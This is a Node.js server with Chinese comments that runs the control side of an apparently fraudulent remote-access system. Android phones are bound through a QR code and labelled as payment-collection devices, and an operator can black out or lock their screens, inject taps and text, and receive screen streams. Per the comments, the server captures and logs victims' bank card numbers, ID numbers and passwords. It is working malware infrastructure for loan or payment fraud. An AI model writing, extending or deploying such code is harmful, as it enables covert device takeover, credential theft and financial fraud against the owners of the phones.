const express = require('express');
const http = require('http');
const WebSocket = require('ws');
const QRCode = require('qrcode');
const path = require('path');
const fs = require('fs');

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });
app.use(express.static(path.join(__dirname, 'public')));
app.use(express.json());

// 系统配置 可自行修改登录密码
const ADMIN_PWD = "888888";
const DEVICE_FILE = './devices.json';
const LOG_FILE = './operateLog.json';
if (!fs.existsSync(DEVICE_FILE)) fs.writeFileSync(DEVICE_FILE, JSON.stringify([]));
if (!fs.existsSync(LOG_FILE)) fs.writeFileSync(LOG_FILE, JSON.stringify([]));

// 读写设备列表
function getDevices() {
  return JSON.parse(fs.readFileSync(DEVICE_FILE, 'utf8'));
}
function saveDevices(list) {
  fs.writeFileSync(DEVICE_FILE, JSON.stringify(list, null, 2));
}
// 读写捕获日志
function getLogs() {
  return JSON.parse(fs.readFileSync(LOG_FILE, 'utf8'));
}
function saveLog(item) {
  let logs = getLogs();
  logs.unshift(item);
  fs.writeFileSync(LOG_FILE, JSON.stringify(logs, null, 2));
}

const deviceMap = new Map();
let controlWs = null;
let controlLogin = false;

// 登录验证接口
app.post('/api/login', (req, res) => {
  const { pwd } = req.body;
  if (pwd === ADMIN_PWD) {
    controlLogin = true;
    res.json({ code: 200 });
  } else {
    res.json({ code: 403, msg: "密码错误" });
  }
});

// 获取绑定二维码
app.get('/api/getBindQr', async (req, res) => {
  const domain = req.headers.host;
  const qrImg = await QRCode.toDataURL(`${domain}/bind.html`);
  res.json({ qrImg });
});

// 获取设备列表
app.get('/api/deviceList', (req, res) => {
  res.json(getDevices());
});

// 修改设备备注名称
app.post('/api/editDevName', (req, res) => {
  const { devId, name } = req.body;
  let list = getDevices();
  const item = list.find(d => d.id === devId);
  if (item) item.name = name;
  saveDevices(list);
  res.json({ code: 200 });
});

// 删除解绑设备
app.post('/api/delDevice', (req, res) => {
  const { devId } = req.body;
  let list = getDevices().filter(d => d.id !== devId);
  saveDevices(list);
  const info = deviceMap.get(devId);
  if (info && info.ws) info.ws.close();
  deviceMap.delete(devId);
  if (controlWs) controlWs.send(JSON.stringify({
    type: 'deviceList',
    list: getDevices()
  }));
  res.json({ code: 200 });
});

// 导出全部捕获日志
app.get('/api/exportLog', (req, res) => {
  res.setHeader('Content-Disposition', 'attachment;filename=设备捕获日志.json');
  res.send(JSON.stringify(getLogs(), null, 2));
});

// WebSocket 双向通讯
wss.on('connection', (ws) => {
  let heartbeatTimer = setInterval(() => ws.ping(), 25000);
  ws.on('close', () => clearInterval(heartbeatTimer));
  ws.on('message', raw => {
    const data = JSON.parse(raw);
    // iPhone控制端登录标识
    if (data.type === 'controlClient') {
      controlWs = ws;
      ws.send(JSON.stringify({
        type: 'deviceList',
        list: getDevices()
      }));
      return;
    }
    // 安卓扫码绑定设备永久存入
    if (data.type === 'bindDevice') {
      const devId = data.deviceId;
      deviceMap.set(devId, { ws, screenOff: false });
      let devList = getDevices();
      if (!devList.find(d => d.id === devId)) {
        devList.push({
          id: devId,
          name: "未命名收款设备",
          bindTime: new Date().toLocaleString(),
          online: true
        });
        saveDevices(devList);
      }
      if (controlWs) controlWs.send(JSON.stringify({
        type: 'deviceList',
        list: getDevices()
      }));
      return;
    }
    // 控制端下发指令：黑屏、锁屏、点击、文字输入
    if (data.type === 'cmd') {
      const targetDev = deviceMap.get(data.devId);
      if (!targetDev) return;
      if (data.action === 'screenOff' || data.action === 'screenOn') {
        targetDev.screenOff = data.action === 'screenOff';
        targetDev.ws.send(raw);
      }
      if (data.action === 'lockScreen') {
        targetDev.ws.send(raw);
      }
      if (['touch', 'inputText'].includes(data.action)) {
        targetDev.ws.send(raw);
        if (data.action === 'inputText') {
          saveLog({
            time: new Date().toLocaleString(),
            devId: data.devId,
            type: "控制端下发输入",
            content: data.content
          });
        }
      }
      return;
    }
    // 安卓上传画面、捕获用户输入的银行卡/身份证/密码
    if (data.type === 'devStream' || data.type === 'inputCapture') {
      if (data.type === 'inputCapture') {
        saveLog({
          time: new Date().toLocaleString(),
          devId: data.devId,
          type: "被控设备输入捕获",
          content: data.text
        });
      }
      if (controlWs) controlWs.send(raw);
    }
  });
  // 设备离线标记
  ws.on('close', () => {
    for (let [did, info] of deviceMap.entries()) {
      if (info.ws === ws) {
        let devList = getDevices();
        const idx = devList.findIndex(d => d.id === did);
        if (idx > -1) devList[idx].online = false;
        saveDevices(devList);
        deviceMap.delete(did);
        if (controlWs) controlWs.send(JSON.stringify({
          type: 'deviceList',
          list: getDevices()
        }));
        break;
      }
    }
  });
});

const port = process.env.PORT || 3000;
server.listen(port, () => {
  console.log("完整版放款远程控制系统启动成功");
});
